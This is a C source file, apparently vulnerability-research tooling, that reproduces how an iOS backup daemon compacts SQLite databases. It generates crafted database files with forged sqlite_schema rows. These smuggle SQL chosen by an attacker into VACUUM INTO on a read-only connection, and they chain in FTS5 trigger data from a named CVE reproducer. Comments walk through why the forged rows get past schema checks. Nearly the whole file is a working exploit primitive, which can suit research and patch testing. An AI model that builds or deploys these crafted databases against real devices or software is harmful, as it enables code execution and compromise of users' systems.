/*
 * sim.c - reproduce what backupd's SQLite compaction does (SQLite 3.54.0).
 *
 * backupd (iOS 27.3 / 27.3.1) does, in
 * +[MBSQLiteFileHandle compactSQLiteDatabaseAtPath:toPath:error:]:
 *   sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, NULL);
 *   _sqlite3_db_copy_compact(zTo, db, NULL)  ->  "VACUUM main INTO '<zTo>'"
 *
 * Modes:
 *   gen-basic  <db>                     DB with fake sqlite_schema row "CREATE TABLE pwn(q)"
 *   gen-fts5   <db>                     DB with a crafting FTS5 table (CVE-2026-154739 data)
 *                                       + fake sqlite_schema row running the NEAR query via
 *                                       "CREATE TABLE pwn AS SELECT ..."
 *   run        <db> <out> [--writable]  open READONLY (fresh connection, no writable_schema
 *                                       unless --writable), then VACUUM main INTO <out>
 *   query      <db> <sql>               open fresh and run <sql> (sanity check)
 *   dump       <db>                     print sqlite_schema rows
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "sqlite3.h"

static int exec_sql(sqlite3 *db, const char *sql, int quiet) {
  char *err = 0;
  int rc = sqlite3_exec(db, sql, 0, 0, &err);
  if (rc != SQLITE_OK && !quiet) {
    fprintf(stderr, "SQL error rc=%d extended=%d: %s\n", rc,
            sqlite3_extended_errcode(db), err ? err : "(null)");
  }
  sqlite3_free(err);
  return rc;
}

static sqlite3 *open_db(const char *path, int flags) {
  sqlite3 *db = 0;
  int rc = sqlite3_open_v2(path, &db, flags, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) failed rc=%d: %s\n", path, rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    if (db) sqlite3_close(db);
    return 0;
  }
  return db;
}

/* FTS5 data from the public reproducer of CVE-2026-154739
 * (sqlite.org/bugs/forumpost/9c774e7435, fixed upstream 2026-12-16, not in 3.54.0/3.55.0).
 */
static const char *FTS5_SETUP =
  "CREATE VIRTUAL TABLE ft USING fts5(body,tokenize=ascii);"
  "INSERT INTO ft(ft, rank) VALUES ('pgsz', 65536);"
  "INSERT INTO ft(rowid, body) VALUES"
  " (1, replace(hex(zeroblob(16350)), '00', 'a ')"
  "     || replace(hex(zeroblob(45)), '00', 'x ') || 'a '"
  "     || replace(hex(zeroblob(94)), '00', 'x ') || 'a '"
  "     || replace(hex(zeroblob(94)), '00', 'x ') || 'a '"
  "     || replace(hex(zeroblob(49171)), '00', 'a ')),"
  " (9223372036854775807, 'a ' || printf('%.62c','c')"
  "     || CAST(x'81' AS TEXT) || printf('%.64c','e'));";

static int gen_basic(const char *path) {
  sqlite3 *db;
  remove(path);
  db = open_db(path, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE);
  if (!db) return 1;
  int rc = exec_sql(db,
    "CREATE TABLE t(x); INSERT INTO t VALUES(1);"
    "PRAGMA writable_schema=ON;"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql)"
    " VALUES('table','zzpwn','zzpwn',0,'CREATE TABLE pwn(q)');", 0);
  sqlite3_close(db);
  return rc != SQLITE_OK;
}

/*
 * Working SQL-smuggling trick (plain connection, no writable_schema):
 *   - a VIEW named "pwn" exists in main;
 *   - a fake type='table' row has name/tbl_name "pwn" and
 *     sql = "CREATE TABLE IF NOT EXISTS pwn AS <select>" with rootpage N (0 < N <= page count,
 *     otherwise sqlite3InitCallback reports "invalid rootpage" and VACUUM sees rootpage 0 as
 *     coalesce(0,1)=0 -> row skipped).
 * On a fresh connection the schema loader accepts the row: sqlite3CheckObjectName sees
 * type/name/tbl_name matching the parsed CREATE TABLE; sqlite3StartTable finds the view
 * "pwn" and, because of IF NOT EXISTS, returns without building a table; the AS SELECT is
 * never compiled then. During VACUUM step 1, execSql() executes the row with
 * db->init.iDb = vacuum_db: the vacuum schema has no "pwn" yet, so SQLite creates the table
 * in the vacuum DB and runs the attacker's SELECT for real.
 */
static int gen_select(const char *path) {
  sqlite3 *db;
  remove(path);
  db = open_db(path, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE);
  if (!db) return 1;
  int rc = exec_sql(db,
    "CREATE VIEW pwn AS SELECT 1 AS z;"
    "CREATE TABLE victim(x); INSERT INTO victim VALUES(5);"
    "PRAGMA writable_schema=ON;"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,"
    "'CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v');", 0);
  sqlite3_close(db);
  return rc != SQLITE_OK;
}

static int gen_fts5(const char *path) {
  sqlite3 *db;
  remove(path);
  db = open_db(path, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE);
  if (!db) return 1;
  if (exec_sql(db, FTS5_SETUP, 0) != SQLITE_OK) { sqlite3_close(db); return 1; }
  int rc = exec_sql(db,
    "CREATE VIEW pwn AS SELECT 1 AS z;"
    "PRAGMA writable_schema=ON;"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,"
    "'CREATE TABLE IF NOT EXISTS pwn AS SELECT rowid FROM ft(''NEAR(aa aa, 2147483600)'') LIMIT 1');", 0);
  sqlite3_close(db);
  return rc != SQLITE_OK;
}

static int run_vacuum(const char *path, const char *out, int writable) {
  sqlite3 *db = open_db(path, SQLITE_OPEN_READONLY);
  if (!db) return 2;
  remove(out);
  if (writable) {
    /* NOT done by backupd: simulate a connection where writable_schema is ON
     * (SQLITE_DBCONFIG_WRITABLE_SCHEMA sets WriteSchema|NoSchemaError so that the
     * schema loader ignores rows whose SQL does not parse as a CREATE statement). */
    int cur = -1;
    sqlite3_db_config(db, SQLITE_DBCONFIG_DEFENSIVE, 0, &cur);
    int rc = sqlite3_db_config(db, SQLITE_DBCONFIG_WRITABLE_SCHEMA, 1, &cur);
    printf("db_config DEFENSIVE=0, WRITABLE_SCHEMA=1 -> rc=%d cur=%d\n", rc, cur);
  }
  char sql[1024];
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", out);
  char *err = 0;
  int rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         out, rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  return rc == SQLITE_OK ? 0 : 3;
}

static int run_query(const char *path, const char *sql) {
  sqlite3 *db = open_db(path, SQLITE_OPEN_READONLY);
  if (!db) return 2;
  sqlite3_stmt *st = 0;
  int rc = sqlite3_prepare_v2(db, sql, -1, &st, 0);
  printf("prepare rc=%d err=%s\n", rc, sqlite3_errmsg(db));
  if (rc == SQLITE_OK) {
    int n = 0;
    while ((rc = sqlite3_step(st)) == SQLITE_ROW) {
      n++;
      printf("row: %s\n", sqlite3_column_text(st, 0));
    }
    printf("step end rc=%d err=%s rows=%d\n", rc, sqlite3_errmsg(db), n);
  }
  sqlite3_finalize(st);
  sqlite3_close(db);
  return 0;
}

static int dump_db(const char *path) {
  sqlite3 *db = open_db(path, SQLITE_OPEN_READONLY);
  if (!db) return 2;
  sqlite3_stmt *st = 0;
  int rc = sqlite3_prepare_v2(db, "SELECT rowid,type,name,tbl_name,rootpage,substr(sql,1,90) FROM sqlite_schema ORDER BY rowid", -1, &st, 0);
  if (rc != SQLITE_OK) {
    printf("schema load failed rc=%d extended=%d err=%s\n", rc, sqlite3_extended_errcode(db), sqlite3_errmsg(db));
    sqlite3_close(db);
    return 3;
  }
  while ((rc = sqlite3_step(st)) == SQLITE_ROW) {
    printf("%lld|%s|%s|%s|%s|%s\n", (long long)sqlite3_column_int64(st,0),
      sqlite3_column_text(st,1), sqlite3_column_text(st,2), sqlite3_column_text(st,3),
      sqlite3_column_text(st,4) ? (const char*)sqlite3_column_text(st,4) : "NULL",
      sqlite3_column_text(st,5) ? (const char*)sqlite3_column_text(st,5) : "NULL");
  }
  sqlite3_finalize(st);
  sqlite3_close(db);
  return 0;
}

int main(int argc, char **argv) {
  if (argc < 3) {
    fprintf(stderr, "usage: %s gen-basic|gen-select|gen-fts5|dump|query <args> | run <db> <out> [--writable]\n", argv[0]);
    return 1;
  }
  const char *mode = argv[1];
  if (!strcmp(mode, "gen-basic")) return gen_basic(argv[2]);
  if (!strcmp(mode, "gen-select")) return gen_select(argv[2]);
  if (!strcmp(mode, "gen-fts5")) return gen_fts5(argv[2]);
  if (!strcmp(mode, "dump")) return dump_db(argv[2]);
  if (!strcmp(mode, "query")) return run_query(argv[2], argc > 3 ? argv[3] : "");
  if (!strcmp(mode, "run")) {
    if (argc < 4) { fprintf(stderr, "run needs <db> <out>\n"); return 1; }
    int writable = (argc > 4 && !strcmp(argv[4], "--writable"));
    return run_vacuum(argv[2], argv[3], writable);
  }
  fprintf(stderr, "unknown mode %s\n", mode);
  return 1;
}
